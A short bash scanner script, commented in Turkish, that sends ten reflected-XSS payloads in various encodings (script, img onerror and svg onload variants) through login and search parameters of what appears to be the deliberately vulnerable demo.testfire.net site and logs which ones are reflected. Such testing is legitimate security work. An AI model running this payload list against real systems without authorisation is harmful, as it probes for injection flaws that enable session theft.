#!/data/data/com.termux/files/usr/bin/bash
BASE="http://demo.testfire.net"
OUT="xss_retest_results.txt"
: > "$OUT"
echo "[*] XSS reflection retest - $(date)" | tee -a "$OUT"

# Farkli encoding varyantlari
PAYLOADS=(
  '<script>alert(1)</script>'
  '%3Cscript%3Ealert(1)%3C/script%3E'
  '&lt;script&gt;alert(1)&lt;/script&gt;'
  '&#60;script&#62;alert(1)&#60;/script&#62;'
  '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;'
  '%253Cscript%253Ealert(1)%253C/script%253E'
  '<img src=x onerror=alert(1)>'
  '%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E'
  '"><svg/onload=alert(1)>'
  '%22%3E%3Csvg%2Fonload%3Dalert(1)%3E'
)

ENDPOINTS=("/login.jsp" "/index.jsp")
COUNT=0
MAX=45

for ep in "${ENDPOINTS[@]}"; do
  for p in "${PAYLOADS[@]}"; do
    for param in "uid" "passw" "query" "search" "name"; do
      [ "$COUNT" -ge "$MAX" ] && break 3
      COUNT=$((COUNT+1))
      URL="$BASE$ep?$param=$p"
      BODY=$(curl -s -m 10 -A "Mozilla/5.0" "$URL")
      # Yansima kontrolu: ham payload veya decode edilmis hali body'de var mi
      DEC=$(printf '%b' "${p//%/\\x}" 2>/dev/null)
      if echo "$BODY" | grep -qF "$p" || { [ -n "$DEC" ] && echo "$BODY" | grep -qF "$DEC"; }; then
        echo "[REFLECT] #$COUNT $URL" | tee -a "$OUT"
      else
        echo "[no-reflect] #$COUNT $URL" >> "$OUT"
      fi
    done
  done
done
echo "[*] Toplam deneme: $COUNT" | tee -a "$OUT"
echo "[*] Rapor: $PWD/$OUT"
